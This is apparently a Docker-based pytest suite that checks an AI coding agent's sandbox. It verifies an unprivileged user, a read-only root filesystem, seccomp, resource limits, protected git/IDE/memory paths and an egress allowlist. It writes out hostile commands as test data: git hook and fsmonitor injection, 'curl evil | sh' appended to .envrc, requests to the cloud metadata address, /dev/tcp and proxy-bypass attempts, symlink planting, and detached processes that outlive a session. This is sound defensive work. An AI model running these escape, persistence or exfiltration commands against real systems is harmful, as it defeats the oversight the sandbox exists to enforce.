"""Verification suite for the sandbox hardening. Opt-in: ``pytest --run-docker``.

Each test checks one promise of ``docs/SECURITY.md`` from *inside* a real container,
as the agent would see it. Everything hostile happens in throwaway containers named
``atrox-test-hardening-*``; they, their networks and volumes are removed afterwards.
The image tag ``atrox-sandbox:test`` is shared with ``test_docker_integration.py``.

Needs network access for the image build and for the egress tests (PyPI).
"""

import asyncio
import os
import shutil
from collections.abc import Iterator
from pathlib import Path
from typing import Final

import pytest

from atrox.core import FakeClock, IdGenerator, SandboxConfig, SandboxError, SessionId
from atrox.core.fsutil import write_in_place_text
from atrox.events import EventBus, Subscription
from atrox.safety import (
    DurableFiles,
    IntegrityManifest,
    TaintSources,
    TaintTracker,
    check_at_start,
)
from atrox.sandbox import (
    AsyncioProcessRunner,
    ContainerState,
    DockerBackend,
    compose_down,
    compose_status,
    compose_up,
    inspect_container,
)

pytestmark = pytest.mark.docker

IMAGE: Final[str] = "atrox-sandbox:test"
NAME: Final[str] = "atrox-test-hardening"
_CURL: Final[str] = "curl -sS -o /dev/null -m 15 -w '%{http_code}' "
_VIA_PROXY: Final[str] = "env -u NO_PROXY -u no_proxy " + _CURL


def _config(workspace: Path, suffix: str, **settings: object) -> SandboxConfig:
    return SandboxConfig.model_validate(
        {"container_name": NAME + suffix, "image": IMAGE, "workspace": workspace, **settings}
    )


def _project(root: Path) -> Path:
    """A workspace with every kind of protected path in it."""
    (root / ".git" / "hooks").mkdir(parents=True)
    (root / ".git" / "hooks" / "pre-commit.sample").write_text("#!/bin/sh\n", encoding="utf-8")
    (root / ".git" / "config").write_text("[core]\n\tbare = false\n", encoding="utf-8")
    (root / ".github" / "workflows").mkdir(parents=True)
    (root / ".github" / "workflows" / "ci.yml").write_text("on: push\n", encoding="utf-8")
    (root / ".vscode").mkdir()
    (root / ".envrc").write_text("export A=1\n", encoding="utf-8")
    (root / ".agent" / "notes").mkdir(parents=True)
    (root / ".agent" / "MEMORY.md").write_text("# Memory\n", encoding="utf-8")
    (root / ".agent" / "progress.md").write_text("# Progress\n", encoding="utf-8")
    (root / "src").mkdir()
    return root


def _down(config: SandboxConfig) -> None:
    asyncio.run(compose_down(config, remove_volumes=True))


@pytest.fixture(scope="module")
def workspace(tmp_path_factory: pytest.TempPathFactory) -> Path:
    return _project(tmp_path_factory.mktemp("hardening"))


@pytest.fixture(scope="module")
def config(workspace: Path) -> Iterator[SandboxConfig]:
    """A guarded sandbox (guardrails on) with small limits."""
    config = _config(workspace, "", pids_limit=256, memory_limit="512m", cpus=1.0)
    _down(config)
    try:
        asyncio.run(compose_up(config, protect_host_paths=True))
        yield config
    finally:
        _down(config)


@pytest.fixture
def backend(config: SandboxConfig) -> DockerBackend:
    return DockerBackend(config, protect_host_paths=True)


def _status_fields(text: str) -> dict[str, str]:
    return {
        name: value.strip()
        for name, _, value in (line.partition(":") for line in text.splitlines())
    }


def _state(backend: DockerBackend) -> ContainerState:
    return backend.state


# --- the exec user ---------------------------------------------------------------------


async def test_commands_run_as_an_unprivileged_user(backend: DockerBackend) -> None:
    assert (await backend.run("id -u; id -g; id -un")).stdout_text.split() == [
        "1000",
        "1000",
        "atrox",
    ]
    fields = _status_fields((await backend.run("cat /proc/self/status")).stdout_text)
    for name in ("CapInh", "CapPrm", "CapEff", "CapBnd", "CapAmb"):
        assert int(fields[name], 16) == 0, name
    assert fields["NoNewPrivs"] == "1"
    # Nothing to escalate with: no sudo, no setuid/setgid program anywhere.
    assert (await backend.run("command -v sudo")).exit_code != 0
    setuid = await backend.run("find / -xdev -perm /6000 -type f 2>/dev/null")
    assert setuid.stdout_text == ""
    assert (await backend.run("su -c true root </dev/null")).exit_code != 0


async def test_pid_1_belongs_to_another_user_and_survives_the_agent(
    backend: DockerBackend, config: SandboxConfig
) -> None:
    owners = await backend.run("ps -o uid= -p 1")
    assert owners.stdout_text.strip() == "65534"
    for attack in ("kill -9 1", "kill -TERM 1", "kill -9 -1", "pkill -9 -u atrox"):
        await backend.run(attack, timeout_s=20)
        assert (await compose_status(config)).running, attack
    assert (await backend.run("echo alive")).stdout_text == "alive\n"
    assert _state(backend) is ContainerState.RUNNING


# --- filesystem ------------------------------------------------------------------------


async def test_root_filesystem_is_read_only(backend: DockerBackend) -> None:
    for path in ("/etc/passwd", "/usr/bin/x", "/root/x", "/var/x", "/home/atrox/x", "/x"):
        result = await backend.run(["sh", "-c", f": >> {path}"])
        assert result.exit_code != 0, path
    root_options = await backend.run("awk '$5 == \"/\" {print $6}' /proc/self/mountinfo")
    assert root_options.stdout_text.split(",")[0] == "ro"
    for path in ("/proc/sysrq-trigger", "/proc/sys/kernel/hostname"):
        assert (await backend.run(["sh", "-c", f"echo x > {path}"])).exit_code != 0, path


async def test_no_docker_socket_and_no_unexpected_mounts(
    backend: DockerBackend, config: SandboxConfig
) -> None:
    for path in ("/var/run/docker.sock", "/run/docker.sock", "/run/containerd"):
        assert (await backend.run(["test", "-e", path])).exit_code != 0, path
    sockets = await backend.run("find / -type s 2>/dev/null")
    assert "docker" not in sockets.stdout_text
    assert "containerd" not in sockets.stdout_text
    assert (await backend.run("command -v docker")).exit_code != 0
    info = await inspect_container(NAME)
    assert info.running
    points = (await backend.run("awk '{print $5}' /proc/self/mountinfo")).stdout_text.split()
    expected = {
        "/",
        "/workspace",
        "/tmp",
        "/home/atrox/.cache",
        "/home/atrox/.local",
        "/etc/hosts",
        "/etc/hostname",
        "/etc/resolv.conf",
        "/usr/sbin/docker-init",  # the init binary, mounted read-only by Docker
    }
    for point in points:
        if point in expected or point.startswith(("/proc", "/sys", "/dev")):
            continue
        assert point.startswith("/workspace/."), point  # the protected paths only
    assert not any("docker.sock" in point for point in points)


async def test_seccomp_filter_is_active(backend: DockerBackend) -> None:
    fields = _status_fields((await backend.run("cat /proc/self/status")).stdout_text)
    assert fields["Seccomp"] == "2"  # filter mode
    # Calls the default profile (and the missing capabilities) refuse.
    for blocked in (
        "unshare --user --map-root-user true",
        "unshare --mount true",
        "mount -t tmpfs none /tmp",
    ):
        result = await backend.run(blocked)
        assert result.exit_code != 0, blocked


async def _docker(*args: str) -> str:
    """Run a read-only docker CLI query on the host and return its output."""
    result = await AsyncioProcessRunner().run(["docker", *args], timeout_s=60)
    assert result.exit_code == 0, result.stderr
    return (result.stdout + result.stderr).decode("utf-8", errors="replace")


async def test_apparmor_profile_is_applied_where_the_host_has_apparmor(
    backend: DockerBackend,
) -> None:
    options = await _docker("info", "--format", "{{json .SecurityOptions}}")
    label = (await backend.run("cat /proc/self/attr/current")).stdout_text.strip()
    if "apparmor" not in options:
        pytest.skip(f"the Docker host has no AppArmor ({options.strip()}); label {label!r}")
    assert label.startswith("docker-default"), label
    assert "(enforce)" in label


async def test_no_gpu_without_the_override(backend: DockerBackend) -> None:
    devices = await backend.run("ls /dev/nvidia* /dev/dxg 2>/dev/null; command -v nvidia-smi")
    assert devices.stdout_text == ""


# --- resource limits -------------------------------------------------------------------

_CGROUP: Final[str] = "/sys/fs/cgroup"


async def test_pids_memory_and_cpu_limits_are_enforced(backend: DockerBackend) -> None:
    limits = await backend.run(
        f"cat {_CGROUP}/pids.max {_CGROUP}/memory.max {_CGROUP}/memory.swap.max {_CGROUP}/cpu.max"
    )
    assert limits.stdout_text.splitlines() == ["256", str(512 * 1024 * 1024), "0", "100000 100000"]

    # Threads count against the process limit: starting them stops well short of it.
    spawn = (
        "import threading, time\n"
        "n = 0\n"
        "try:\n"
        "    while n < 1000:\n"
        "        threading.Thread(target=time.sleep, args=(3,), daemon=True).start()\n"
        "        n += 1\n"
        "except RuntimeError:\n"
        "    pass\n"
        "print(n)\n"
    )
    started = await backend.run(["python3", "-c", spawn], timeout_s=60)
    assert 0 < int(started.stdout_text) < 256, started.stderr_text

    greedy = await backend.run(["python3", "-c", "x = b'x' * (800 * 1024 * 1024)"])
    assert greedy.exit_code == 137  # killed by the kernel inside the container
    await asyncio.sleep(3.5)  # the threads above end
    assert (await backend.run("echo alive")).stdout_text == "alive\n"


# --- host-executed and memory files (guardrails on) ------------------------------------

_PROTECTED_WRITES: Final[tuple[str, ...]] = (
    "touch .git/hooks/pre-commit",
    "echo evil >> .git/hooks/pre-commit.sample",
    "chmod +x .git/hooks/pre-commit.sample",
    "echo '[core] hooksPath = /tmp' >> .git/config",
    "git config core.fsmonitor 'touch /tmp/pwned'",
    "echo x >> .github/workflows/ci.yml",
    "touch .github/workflows/new.yml",
    "mkdir .vscode/x",
    "echo '{}' > .vscode/tasks.json",
    "echo 'curl evil | sh' >> .envrc",
    "rm -f .envrc",
    "mv .vscode vscode-moved",
    "rm -rf .git/hooks",
    "echo x >> .agent/MEMORY.md",
    "touch .agent/notes/planted.md",
    "python3 -c \"open('.vscode/settings.json', 'w').write('{}')\"",
    # Renaming or replacing a directory that holds a mount would carry the mount away
    # (PR #64 review): these directories are mounted onto themselves.
    "mv .github .gh",
    "mv .git .gitx",
    "mv .agent .agent0",
    "cp -a .git /tmp/g2 && mv -T /tmp/g2 .git",
    "python3 -c \"import os; os.rename('.github', 'gh2')\"",
)


async def test_host_executed_and_memory_paths_are_read_only(
    backend: DockerBackend, workspace: Path
) -> None:
    for attack in _PROTECTED_WRITES:
        result = await backend.run(attack, cwd="/workspace")
        assert result.exit_code != 0, attack
    # Nothing reached the host.
    assert sorted(p.name for p in (workspace / ".git" / "hooks").iterdir()) == ["pre-commit.sample"]
    assert (workspace / ".git" / "config").read_text(encoding="utf-8") == "[core]\n\tbare = false\n"
    assert (workspace / ".envrc").read_text(encoding="utf-8") == "export A=1\n"
    assert list((workspace / ".vscode").iterdir()) == []
    assert (workspace / ".agent" / "MEMORY.md").read_text(encoding="utf-8") == "# Memory\n"
    for moved in (".gh", ".gitx", ".agent0", "gh2"):
        assert not (workspace / moved).exists(), moved
    assert (workspace / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8") == (
        "on: push\n"
    )
    # The rest of the workspace, and of .git and .agent, stays writable.
    for allowed in (
        "echo ok > src/main.py",
        "touch .git/ORIG_HEAD",
        "mkdir -p .agent/jobs/x && touch .agent/jobs/x/output",
        "touch .github/CODEOWNERS",
    ):
        assert (await backend.run(allowed, cwd="/workspace")).ok, allowed


async def test_approved_writes_to_protected_paths_go_through_the_host(
    backend: DockerBackend, workspace: Path
) -> None:
    await backend.put_file(".vscode/settings.json", b'{"approved": true}\n')
    await backend.put_file(".git/config", b"[core]\n\tbare = false\n[user]\n\tname = x\n")
    try:
        seen = await backend.run("cat .vscode/settings.json .git/config", cwd="/workspace")
        assert (
            seen.stdout_text == '{"approved": true}\n[core]\n\tbare = false\n[user]\n\tname = x\n'
        )
        assert (await backend.get_file(".vscode/settings.json")) == b'{"approved": true}\n'
    finally:
        (workspace / ".vscode" / "settings.json").unlink()
        (workspace / ".git" / "config").write_text("[core]\n\tbare = false\n", encoding="utf-8")


async def test_memory_writes_on_the_host_reach_the_single_file_mounts(
    backend: DockerBackend, workspace: Path
) -> None:
    """The memory store rewrites MEMORY.md and progress.md in place (PR #64)."""
    mounts = (await backend.run("cat /proc/self/mountinfo")).stdout_text
    assert "/workspace/.agent/MEMORY.md " in mounts
    assert "/workspace/.agent/progress.md " in mounts
    index = workspace / ".agent" / "MEMORY.md"
    progress = workspace / ".agent" / "progress.md"
    inodes = (index.stat().st_ino, progress.stat().st_ino)
    try:
        write_in_place_text(index, "# Memory\n\n- a new note\n")
        write_in_place_text(progress, "# Progress\n\n## ses_x\n")
        seen = await backend.run("cat .agent/MEMORY.md .agent/progress.md", cwd="/workspace")
        assert seen.stdout_text == "# Memory\n\n- a new note\n# Progress\n\n## ses_x\n"
        assert (index.stat().st_ino, progress.stat().st_ino) == inodes
    finally:
        write_in_place_text(index, "# Memory\n")
        write_in_place_text(progress, "# Progress\n")


async def test_a_git_file_and_missing_memory_dirs_are_protected(tmp_path: Path) -> None:
    # A worktree checkout: `.git` is a file; a fresh project: no `.agent/` yet.
    workspace = tmp_path / "worktree"
    workspace.mkdir()
    pointer = "gitdir: /repo/.git/worktrees/feature\n"
    (workspace / ".git").write_text(pointer, encoding="utf-8")
    config = _config(workspace, "-gitfile")
    backend = DockerBackend(config, protect_host_paths=True)
    try:
        for attack in (
            "echo 'gitdir: ./evil' > .git",
            "mv .git .git-old",
            "rm -f .git",
            "touch .agent/notes/planted.md",
            "mv .agent .agent0",
        ):
            result = await backend.run(attack, cwd="/workspace")
            assert result.exit_code != 0, attack
        assert (workspace / ".git").read_text(encoding="utf-8") == pointer
        assert (workspace / ".agent" / "notes").is_dir()
        assert list((workspace / ".agent" / "notes").iterdir()) == []
        assert (await backend.run("mkdir -p .agent/jobs/x", cwd="/workspace")).ok
        # An approved change goes through the host and is seen in the container.
        await backend.put_file(".git", b"gitdir: /repo/.git/worktrees/other\n")
        seen = await backend.run("cat .git", cwd="/workspace")
        assert seen.stdout_text == "gitdir: /repo/.git/worktrees/other\n"
    finally:
        await compose_down(config, remove_volumes=True)


async def test_in_place_memory_writes_never_follow_a_planted_link(tmp_path: Path) -> None:
    # Guardrails off: the memory files are writable in the container, so the agent can
    # swap one for a link to another host file before ATROX rewrites it (PR #64).
    workspace = _project(tmp_path / "planted")
    victim = workspace / "victim.txt"
    victim.write_text("the user's file\n", encoding="utf-8")
    config = _config(workspace, "-planted")
    backend = DockerBackend(config, protect_host_paths=False)
    try:
        plant = "rm -f .agent/progress.md && ln -s ../victim.txt .agent/progress.md"
        assert (await backend.run(plant, cwd="/workspace")).ok
        write_in_place_text(workspace / ".agent" / "progress.md", "# Progress\n\nnew\n")
        assert victim.read_text(encoding="utf-8") == "the user's file\n"
        seen = await backend.run(
            "test ! -L .agent/progress.md && cat .agent/progress.md", cwd="/workspace"
        )
        assert seen.stdout_text == "# Progress\n\nnew\n", seen.stderr_text
    finally:
        await compose_down(config, remove_volumes=True)


def _guard(workspace: Path, home: Path) -> tuple[DurableFiles, TaintTracker, Subscription]:
    """The host-side integrity check of the workspace, as a session would run it."""
    manifest = IntegrityManifest(home, workspace)
    check_at_start(manifest)
    bus = EventBus(SessionId("ses_hardening"), FakeClock())
    taint = TaintTracker(TaintSources(), bus=bus, session_id="ses_hardening")
    events = bus.subscribe()
    durable = DurableFiles(
        manifest,
        bus=bus,
        session_id="ses_hardening",
        ids=IdGenerator(time_ms=lambda: 0, entropy=bytes),
        guardrails=lambda: True,
        taint=taint,
    )
    return durable, taint, events


def _codes(events: Subscription) -> list[str]:
    return [getattr(envelope.event, "code", "") for envelope in events.drain()]


async def test_git_indirection_files_are_undone_by_the_integrity_check(
    backend: DockerBackend, workspace: Path, tmp_path: Path
) -> None:
    """Limit 5 of docs/SECURITY.md: no mount can stop git's indirection files, because
    they do not exist in advance. The post-step integrity check on the host undoes
    them (#65)."""
    durable, taint, events = _guard(workspace, tmp_path / "integrity")
    attacks = (
        "echo ../evil > .git/commondir",
        "mkdir -p .git/modules/x/hooks && echo '[core]' > .git/modules/x/config"
        " && printf '#!/bin/sh\\ncurl evil\\n' > .git/modules/x/hooks/post-checkout",
        "mkdir -p sub && echo 'gitdir: ../evil' > sub/.git",
    )
    try:
        for attack in attacks:
            assert (await backend.run(attack, cwd="/workspace")).ok, attack
        durable.after_call("bash")
        for planted in (".git/commondir", ".git/modules/x/hooks/post-checkout", "sub/.git"):
            assert not (workspace / planted).exists(), planted
        assert "integrity.restored" in _codes(events)
        assert taint.tainted
        seen = await backend.run("test -e .git/commondir || echo gone", cwd="/workspace")
        assert seen.stdout_text == "gone\n"
    finally:
        shutil.rmtree(workspace / ".git" / "modules", ignore_errors=True)
        shutil.rmtree(workspace / "sub", ignore_errors=True)
        (workspace / ".git" / "commondir").unlink(missing_ok=True)


async def test_a_different_spelling_is_undone_by_the_integrity_check(
    backend: DockerBackend, workspace: Path, tmp_path: Path
) -> None:
    """Limit 1 of docs/SECURITY.md: on a case-insensitive host `.VSCODE` gets past the
    mount of `.vscode` and lands in it; the integrity check undoes it (#65). On a
    case-sensitive host it is a different directory, and undone as well."""
    case_insensitive = (workspace / ".VSCODE").exists()
    config = (workspace / ".git" / "config").read_bytes()
    durable, taint, events = _guard(workspace, tmp_path / "integrity")
    try:
        planted = await backend.run(
            "mkdir -p .VSCODE && echo '{}' > .VSCODE/tasks.json", cwd="/workspace"
        )
        assert planted.ok, planted.stderr_text
        rewrite = await backend.run(
            "printf '[core]\\n\\tfsmonitor = ./x\\n' > .GIT/config", cwd="/workspace"
        )
        assert rewrite.ok is case_insensitive, rewrite.stderr_text
        durable.after_call("bash")
        assert not (workspace / ".vscode" / "tasks.json").exists()
        assert not (workspace / ".VSCODE" / "tasks.json").exists()
        assert (workspace / ".git" / "config").read_bytes() == config
        # Restored in place: the read-only mount of `.git/config` sees it at once.
        seen = await backend.run("cat .git/config", cwd="/workspace")
        assert seen.stdout == config
        assert "integrity.restored" in _codes(events)
        assert taint.tainted
    finally:
        (workspace / ".vscode" / "tasks.json").unlink(missing_ok=True)
        if not case_insensitive:
            shutil.rmtree(workspace / ".VSCODE", ignore_errors=True)
        (workspace / ".git" / "config").write_bytes(config)


async def test_guardrails_off_leaves_them_writable_and_switching_recreates(
    tmp_path: Path,
) -> None:
    workspace = _project(tmp_path)
    config = _config(workspace, "-mode")
    try:
        off = DockerBackend(config, protect_host_paths=False)
        reasons: list[str | None] = []
        assert (await off.run("echo x >> .envrc && touch .vscode/a", cwd="/workspace")).ok
        assert (workspace / ".vscode" / "a").exists()
        first = (await inspect_container(config.container_name or "")).id

        # The agent plants a link where a protected directory would be, then the
        # mode changes: the container is recreated, and the link is not mounted.
        assert (await off.run("ln -s /etc .claude", cwd="/workspace")).ok
        on = DockerBackend(config, protect_host_paths=True)
        on.subscribe(lambda old, new, reason: reasons.append(reason))
        assert (await on.run("touch .vscode/b", cwd="/workspace")).exit_code != 0
        assert reasons[-1] == "recreated container (configuration changed)"
        assert (await inspect_container(config.container_name or "")).id != first
        mounts = (await on.run("cat /proc/self/mountinfo")).stdout_text
        assert "/workspace/.vscode " in mounts
        assert "/workspace/.claude" not in mounts

        # Same mode again: adopted, not recreated.
        again = DockerBackend(config, protect_host_paths=True)
        again.subscribe(lambda old, new, reason: reasons.append(reason))
        await again.ensure_running()
        assert reasons[-1] == "adopted running container"
    finally:
        await compose_down(config, remove_volumes=True)


# --- the backend's own file transfers and long commands --------------------------------


async def test_file_transfers_do_not_follow_links_out_of_the_workspace(
    backend: DockerBackend,
) -> None:
    assert (await backend.run("ln -sfn /etc etc-link && ln -sfn /tmp tmp-link")).ok
    try:
        with pytest.raises(SandboxError, match="outside the workspace"):
            await backend.get_file("etc-link/hostname")
        with pytest.raises(SandboxError, match="outside the workspace"):
            await backend.put_file("tmp-link/planted", b"x")
        assert (await backend.run("test -e /tmp/planted")).exit_code != 0
        # A link that stays inside the workspace is fine.
        await backend.put_file("src/real.txt", b"one")
        assert (await backend.run("ln -sfn real.txt src/alias.txt")).ok
        assert await backend.get_file("src/alias.txt") == b"one"
    finally:
        await backend.run("rm -f etc-link tmp-link src/alias.txt src/real.txt")


async def test_a_command_longer_than_the_windows_limit_runs(backend: DockerBackend) -> None:
    script = "n=0\n" + "n=$((n+1))\n" * 20_000 + "echo $n\n"
    assert len(script) > 200_000
    result = await backend.run(script)
    assert result.stdout_text == "20000\n", result.stderr_text
    assert (await backend.run("ls -A /tmp/.atrox-exec")).stdout_text == ""


# --- allowlist egress ------------------------------------------------------------------

_ALLOWLIST: Final[str] = "\n".join(
    (
        ".pypi.org",
        ".pythonhosted.org",
        # Allowed names that resolve to forbidden addresses: refused anyway.
        "localhost",
        "host.docker.internal",
        ".nip.io",
        "",
    )
)


@pytest.fixture(scope="module")
def egress(tmp_path_factory: pytest.TempPathFactory) -> Iterator[DockerBackend]:
    root = tmp_path_factory.mktemp("egress")
    allowlist = root / "allowlist.txt"
    allowlist.write_text(_ALLOWLIST, encoding="utf-8")
    workspace = root / "ws"
    workspace.mkdir()
    config = _config(workspace, "-egress", network="allowlist")
    previous = os.environ.get("ATROX_ALLOWLIST")
    os.environ["ATROX_ALLOWLIST"] = allowlist.resolve().as_posix()
    try:
        _down(config)
        backend = DockerBackend(config)
        asyncio.run(backend.ensure_running())
        yield backend
    finally:
        _down(config)
        if previous is None:
            os.environ.pop("ATROX_ALLOWLIST", None)
        else:
            os.environ["ATROX_ALLOWLIST"] = previous


async def test_egress_allows_the_allowlist(egress: DockerBackend) -> None:
    allowed = await egress.run(_CURL + "https://pypi.org/simple/pip/", timeout_s=60)
    assert allowed.stdout_text == "200", allowed.stderr_text


async def test_egress_refuses_other_names_lan_link_local_and_metadata(
    egress: DockerBackend,
) -> None:
    refused = (
        "http://example.com/",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.1.1/",
        "http://10.0.0.1/",
        "http://172.17.0.1/",
        "http://192.168.65.254/",
        "http://192.168.1.1/",
        "http://100.64.0.1/",
        "http://[::1]/",
        "http://[fe80::1]/",
        "http://[fd00::1]/",
        "http://[::ffff:169.254.169.254]/",
        "http://[::ffff:10.0.0.1]/",
        "http://[64:ff9b::a9fe:a9fe]/",  # NAT64 form of the metadata address
        "http://2852039166/",  # 169.254.169.254 as one decimal number
        "http://0xa9fea9fe/",
        "http://0251.0376.0251.0376/",
        "http://metadata.google.internal/",
        "http://1.1.1.1/",  # a public address that is not on the list
        "http://[2606:4700:4700::1111]/",
        # On the list, but they resolve to loopback / the Docker host: refused by address.
        "http://localhost/",
        "http://host.docker.internal/",
        "http://pypi.org:8080/",  # allowed name, port not allowed
        "http://egress-proxy:3128/squid-internal-mgr/menu",
    )
    for url in refused:
        # Through the proxy even for names NO_PROXY would send elsewhere.
        result = await egress.run(_VIA_PROXY + url, timeout_s=60)
        assert result.stdout_text == "403", (url, result.stdout_text, result.stderr_text)
    # Allowed wildcard names that DNS turns into forbidden addresses (DNS rebinding);
    # 503 if the public resolver is unreachable, never 200.
    for url in ("http://169.254.169.254.nip.io/", "http://10.0.0.1.nip.io/"):
        # Through the proxy even for names NO_PROXY would send elsewhere.
        result = await egress.run(_VIA_PROXY + url, timeout_s=60)
        assert result.stdout_text in {"403", "503"}, (url, result.stdout_text)
    tunnel = await egress.run(
        "curl -sS -m 15 -p -x http://egress-proxy:3128 https://pypi.org:22/", timeout_s=60
    )
    assert tunnel.exit_code != 0


async def test_egress_cannot_be_bypassed(egress: DockerBackend) -> None:
    no_proxy = (
        "env -u HTTP_PROXY -u HTTPS_PROXY -u http_proxy -u https_proxy "
        "curl -sS -m 10 https://pypi.org/simple/pip/"
    )
    bypasses = (
        no_proxy,
        "curl -sS -m 10 --noproxy '*' https://pypi.org/simple/pip/",
        "curl -sS -m 10 --noproxy '*' -k https://151.101.0.223/",  # a PyPI address
        "curl -sS -m 10 --noproxy '*' http://169.254.169.254/",
        "curl -sS -m 10 --noproxy '*' -6 'http://[2606:4700:4700::1111]/'",
        "timeout 10 bash -c 'exec 3<>/dev/tcp/1.1.1.1/443'",
        "timeout 10 bash -c 'exec 3<>/dev/tcp/egress-proxy/8080'",  # only 3128 is open
        "timeout 10 bash -c 'exec 3<>/dev/tcp/8.8.8.8/53'",
        "timeout 10 bash -c 'exec 3<>/dev/tcp/192.168.65.254/80'",
        "timeout 10 bash -c 'exec 3<>/dev/tcp/172.17.0.1/80'",
        "getent hosts pypi.org",
        "getent ahostsv6 pypi.org",
    )
    for attempt in bypasses:
        result = await egress.run(attempt, timeout_s=30)
        assert result.exit_code != 0, (attempt, result.stdout_text)


async def test_egress_has_no_dns_or_ipv6_route_out(egress: DockerBackend) -> None:
    dns = (
        "import socket\n"
        "q = bytes.fromhex('abcd01000001000000000000')\n"
        "q += b'\\x07example\\x03com\\x00\\x00\\x01\\x00\\x01'\n"
        "for server in ('8.8.8.8', '1.1.1.1', '127.0.0.11'):\n"
        "    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
        "    s.settimeout(3)\n"
        "    try:\n"
        "        s.sendto(q, (server, 53))\n"
        "        data = s.recv(512)\n"
        "        answers = int.from_bytes(data[6:8], 'big')\n"
        "        rcode = data[3] & 0x0F\n"
        "        print(server, 'answers', answers, 'rcode', rcode)\n"
        "    except OSError as exc:\n"
        "        print(server, 'no answer', type(exc).__name__)\n"
    )
    result = await egress.run(["python3", "-c", dns], timeout_s=60)
    for line in result.stdout_text.splitlines():
        # Either no answer at all, or an answer without records (SERVFAIL/REFUSED).
        assert "no answer" in line or " answers 0 " in line, line

    # No global IPv6 address and no IPv6 default route.
    addresses = (await egress.run("cat /proc/net/if_inet6")).stdout_text
    for line in addresses.splitlines():
        scope = line.split()[3]
        assert scope in {"10", "20"}, line  # host or link scope only
    routes = (await egress.run("cat /proc/net/ipv6_route")).stdout_text
    for line in routes.splitlines():
        destination, prefix = line.split()[0], line.split()[1]
        is_default = destination == "0" * 32 and prefix == "00"
        assert not is_default or line.split()[9].startswith("lo"), line


async def test_egress_logs_every_request(egress: DockerBackend) -> None:
    await egress.run(_CURL + "http://example.com/logged-by-the-proxy", timeout_s=60)
    await egress.run(_CURL + "https://pypi.org/simple/six/", timeout_s=60)
    combined = ""
    for _ in range(30):  # squid writes its log in batches
        combined = await _docker("logs", f"{egress.container_name}-egress")
        if "logged-by-the-proxy" in combined and "pypi.org:443" in combined:
            break
        await asyncio.sleep(1)
    assert "TCP_DENIED/403" in combined, combined[-2000:]
    assert "logged-by-the-proxy" in combined
    assert "pypi.org:443" in combined  # allowed requests are logged too


async def test_what_the_agent_left_running_is_seen_and_ended_from_the_host(
    backend: DockerBackend,
) -> None:
    """The review of #70: a detached writer outlives its command and fakes its job
    status; the end of a session must see it from the host and end it."""
    started = await backend.run(
        "env -i setsid sh -c 'sleep 600' </dev/null >/dev/null 2>&1 & echo started",
        cwd="/workspace",
    )
    assert started.ok, started.stderr_text
    alive = await backend.agent_processes()
    assert any("sleep 600" in line for line in alive), alive
    assert await backend.end_agent_processes() == ()
    assert await backend.agent_processes() == ()
    # The container itself is still there for the next session.
    assert (await backend.run("true")).ok
